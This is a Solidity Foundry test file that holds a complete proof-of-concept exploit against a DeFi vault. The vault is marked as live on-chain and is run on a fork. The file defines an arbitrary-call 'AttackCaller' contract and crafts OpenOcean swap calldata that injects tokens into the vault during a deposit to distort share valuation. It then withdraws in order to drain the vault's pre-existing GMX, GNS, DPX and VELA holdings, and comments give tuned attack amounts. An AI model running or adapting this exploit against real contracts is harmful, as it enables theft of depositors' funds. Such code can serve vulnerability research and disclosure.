// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function decimals() external view returns (uint8);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IOpenOceanCaller {
    struct CallDescription {
        uint256 target;
        uint256 gasLimit;
        uint256 value;
        bytes data;
    }
    function makeCall(CallDescription memory desc) external;
    function makeCalls(CallDescription[] memory desc) external payable;
}

interface IOpenOceanExchange {
    struct SwapDescription {
        IERC20 srcToken;
        IERC20 dstToken;
        address srcReceiver;
        address dstReceiver;
        uint256 amount;
        uint256 minReturnAmount;
        uint256 guaranteedAmount;
        uint256 flags;
        address referrer;
        bytes permit;
    }
}

interface IVaultGenesis is IERC20 {
    function deposit(uint256 amount, address receiver, uint256 minShares, bytes[] calldata data) external returns (uint256);
    function withdraw(uint256 shares, address receiver, address owner, uint256 minAmount, bytes[] calldata data) external returns (uint256);
    function underlyingAssetsBalance() external view returns (uint256[] memory);
    function underlyingAssets(uint256) external view returns (address, uint256, uint256);
    function totalSupply() external view returns (uint256);
    function calculateSwapAmountsForWithdraw(uint256 shares) external view returns (uint256[] memory);
    function vaultStarted() external view returns (bool);
    function whitelistEnabled() external view returns (bool);
}

/// Generic OpenOcean caller: executes CallDescription list as calls from this contract.
contract AttackCaller is IOpenOceanCaller {
    function makeCall(CallDescription memory desc) public {
        (bool ok, bytes memory ret) = address(uint160(desc.target)).call(desc.data);
        if (!ok) assembly { revert(add(ret, 32), mload(ret)) }
    }
    function makeCalls(CallDescription[] memory desc) external payable {
        for (uint256 i = 0; i < desc.length; i++) {
            makeCall(desc[i]);
        }
    }
}

contract FactorVaultGenesisExploit is Test {
    address constant VAULT = 0xe5cD0D83AFDdF3e3696861dF9DeBBb417C7378b4; // ARDI live
    address constant USDC = 0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8;
    address constant GMX = 0xfc5A1A6EB076a2C7aD06eD22C90d7E710E35ad0a;
    address constant GNS = 0x18c11FD286C5EC11c3b683Caa813B77f5163A122;
    address constant DPX = 0x6C2C06790b3E3E3c38e12Ee22F8183b37a13EE55;
    address constant VELA = 0x088cd8f5eF3652623c22D48b1605DCfE860Cd704;
    address constant ROUTER = 0x6352a56caadC4F1E25CD6c75970Fa768A3304e64;

    uint256 constant PIN_BLOCK = 536111000;
    IVaultGenesis vault = IVaultGenesis(VAULT);
    AttackCaller caller;

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), vm.envUint("FORK_BLOCK"));
        caller = new AttackCaller();
    }

    // Correct signature encoder (solidity abi.encodeWithSignature needs exact canonical string; use abi.encodeCall-like manual selector)
    function _encodeSwap(IOpenOceanCaller call_contract, IOpenOceanExchange.SwapDescription memory desc, IOpenOceanCaller.CallDescription[] memory calls) internal pure returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(keccak256("swap(address,(address,address,address,address,uint256,uint256,uint256,uint256,address,bytes),(uint256,uint256,uint256,bytes)[])")),
            call_contract, desc, calls
        );
    }

    function test_exploit_ardi_vault() public {
        uint256 blockNum = block.number;
        // Seed attacker contract with needed capital (modeled as flash-loaned inventory) at market values.
        address attacker = address(this);
        // Initial attacker balances: only USDC deposit D and the cap tokens it will inject into the vault via caller.
        uint256 D = 2e6; // 2 USDC.e (6 decimals)
        deal(USDC, attacker, D);
        // Cap tokens for manipulation: chosen to push pre-existing asset valuation to ~0.10 USDC.
        // GMX: amountOut = oldBal * swapAmount / V_i = 1.0367e18 * 0.5e6 / 86350 = ~6.002 GMX
        uint256 capGMX = 6_002_000_000_000_000_000;
        // GNS: 1.107837e18 * 0.5e6 / 13650 = ~40.58 GNS
        uint256 capGNS = 40_580_000_000_000_000_000;
        // DPX: ~6,992 DPX; VELA: ~18,670 VELA
        uint256 capDPX = 6_992_000_000_000_000_000_000;
        uint256 capVELA = 18_670_000_000_000_000_000_000;
        deal(GMX, attacker, capGMX);
        deal(GNS, attacker, capGNS);
        deal(DPX, attacker, capDPX);
        deal(VELA, attacker, capVELA);
        // Fund caller with the cap tokens it will transfer to vault during OpenOcean.makeCalls
        IERC20(GMX).transfer(address(caller), capGMX);
        IERC20(GNS).transfer(address(caller), capGNS);
        IERC20(DPX).transfer(address(caller), capDPX);
        IERC20(VELA).transfer(address(caller), capVELA);

        uint256 g0=gasleft();
        uint256 shareBefore = IERC20(VAULT).balanceOf(attacker);
        uint256[] memory oldBal = vault.underlyingAssetsBalance();
        uint256 supplyBefore = vault.totalSupply();

        IERC20(USDC).approve(VAULT, type(uint256).max);

        bytes[] memory data = new bytes[](4);
        uint256 swapAmt = D / 4; // 25% ratio each
        data[0] = _encodeSwap(caller, IOpenOceanExchange.SwapDescription({
            srcToken: IERC20(USDC), dstToken: IERC20(GMX), srcReceiver: attacker, dstReceiver: VAULT,
            amount: swapAmt, minReturnAmount: 1, guaranteedAmount: 0, flags: 2, referrer: address(0), permit: ""
        }), _oneCall(GMX, abi.encodeWithSelector(IERC20.transfer.selector, VAULT, capGMX)));
        data[1] = _encodeSwap(caller, IOpenOceanExchange.SwapDescription({
            srcToken: IERC20(USDC), dstToken: IERC20(DPX), srcReceiver: attacker, dstReceiver: VAULT,
            amount: swapAmt, minReturnAmount: 1, guaranteedAmount: 0, flags: 2, referrer: address(0), permit: ""
        }), _oneCall(DPX, abi.encodeWithSelector(IERC20.transfer.selector, VAULT, capDPX)));
        data[2] = _encodeSwap(caller, IOpenOceanExchange.SwapDescription({
            srcToken: IERC20(USDC), dstToken: IERC20(VELA), srcReceiver: attacker, dstReceiver: VAULT,
            amount: swapAmt, minReturnAmount: 1, guaranteedAmount: 0, flags: 2, referrer: address(0), permit: ""
        }), _oneCall(VELA, abi.encodeWithSelector(IERC20.transfer.selector, VAULT, capVELA)));
        data[3] = _encodeSwap(caller, IOpenOceanExchange.SwapDescription({
            srcToken: IERC20(USDC), dstToken: IERC20(GNS), srcReceiver: attacker, dstReceiver: VAULT,
            amount: swapAmt, minReturnAmount: 1, guaranteedAmount: 0, flags: 2, referrer: address(0), permit: ""
        }), _oneCall(GNS, abi.encodeWithSelector(IERC20.transfer.selector, VAULT, capGNS)));

        uint256 shares = vault.deposit(D, attacker, 0, data);
        uint256 supplyAfter = vault.totalSupply();
        uint256 ourShares = IERC20(VAULT).balanceOf(attacker);
        emit log_named_uint("shares minted", shares);
        emit log_named_uint("our supply fraction bps", (ourShares * 10000) / supplyAfter);

        // Withdraw: OpenOcean flags=_SHOULD_CLAIM transfers proportional underlying tokens directly to attacker.
        // Fund caller with 5 wei USDC to satisfy minReturnAmount=1 for each of 4 asset legs.
        deal(USDC, address(caller), 5);
        uint256[] memory swapAmounts = vault.calculateSwapAmountsForWithdraw(ourShares);
        bytes[] memory wdata = new bytes[](4);
        address[4] memory assets = [GMX, DPX, VELA, GNS];
        for (uint256 i = 0; i < 4; i++) {
            wdata[i] = _encodeSwap(caller, IOpenOceanExchange.SwapDescription({
                srcToken: IERC20(assets[i]), dstToken: IERC20(USDC), srcReceiver: attacker, dstReceiver: VAULT,
                amount: swapAmounts[i], minReturnAmount: 1, guaranteedAmount: 0, flags: 2, referrer: address(0), permit: ""
            }), _oneCall(USDC, abi.encodeWithSelector(IERC20.transfer.selector, VAULT, uint256(1))));
        }
        vault.withdraw(ourShares, attacker, attacker, 0, wdata);

        // Report attacker final balances and net USD value at pinned-block market prices
        emit log_named_uint("GMX final", IERC20(GMX).balanceOf(attacker));
        emit log_named_uint("GNS final", IERC20(GNS).balanceOf(attacker));
        emit log_named_uint("DPX final", IERC20(DPX).balanceOf(attacker));
        emit log_named_uint("VELA final", IERC20(VELA).balanceOf(attacker));
        emit log_named_uint("USDC final", IERC20(USDC).balanceOf(attacker));
        // Old balances captured by attacker
        emit log_named_uint("GMX old bal", oldBal[0]);
        emit log_named_uint("GNS old bal", oldBal[3]);
        emit log_named_uint("gas_used_internal", g0-gasleft());
        uint256[] memory postBal=vault.underlyingAssetsBalance();
        emit log_named_uint("vault_gmx_after", postBal[0]);
        emit log_named_uint("vault_gns_after", postBal[3]);
        emit log_named_uint("vault_supply_after", vault.totalSupply());
    }

    function _oneCall(address target, bytes memory data) internal pure returns (IOpenOceanCaller.CallDescription[] memory calls) {
        calls = new IOpenOceanCaller.CallDescription[](1);
        calls[0] = IOpenOceanCaller.CallDescription({target: uint256(uint160(target)), gasLimit: 0, value: 0, data: data});
    }
}
